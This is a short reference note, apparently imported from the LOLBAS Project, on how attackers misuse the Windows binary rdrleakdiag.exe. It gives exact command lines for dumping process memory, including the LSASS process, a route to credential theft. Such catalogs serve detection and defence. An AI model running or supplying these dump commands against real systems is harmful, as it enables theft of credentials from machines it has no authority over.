---
title: "rdrleakdiag.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, dump]
---
# rdrleakdiag.exe

Microsoft Windows resource leak diagnostic tool

## How attackers use it
- **Dump** (T1003): Dump process by PID and create a dump file (creates files called `minidump_<PID>.dmp` and `results_<PID>.hlk`).
  `rdrleakdiag.exe /p 940 /o {PATH_ABSOLUTE:folder} /fullmemdmp /wait 1`
- **Dump** (T1003.001): Dump LSASS process by PID and create a dump file (creates files called `minidump_<PID>.dmp` and `results_<PID>.hlk`).
  `rdrleakdiag.exe /p 832 /o {PATH_ABSOLUTE:folder} /fullmemdmp /wait 1`
- **Dump** (T1003.001): After dumping a process using `/wait 1`, subsequent dumps must use `/snap` (creates files called `minidump_<PID>.dmp` and `results_<PID>.hlk`).
  `rdrleakdiag.exe /p 832 /o {PATH_ABSOLUTE:folder} /fullmemdmp /snap`

## Normal locations
- `c:\windows\system32\rdrleakdiag.exe`
- `c:\Windows\SysWOW64\rdrleakdiag.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
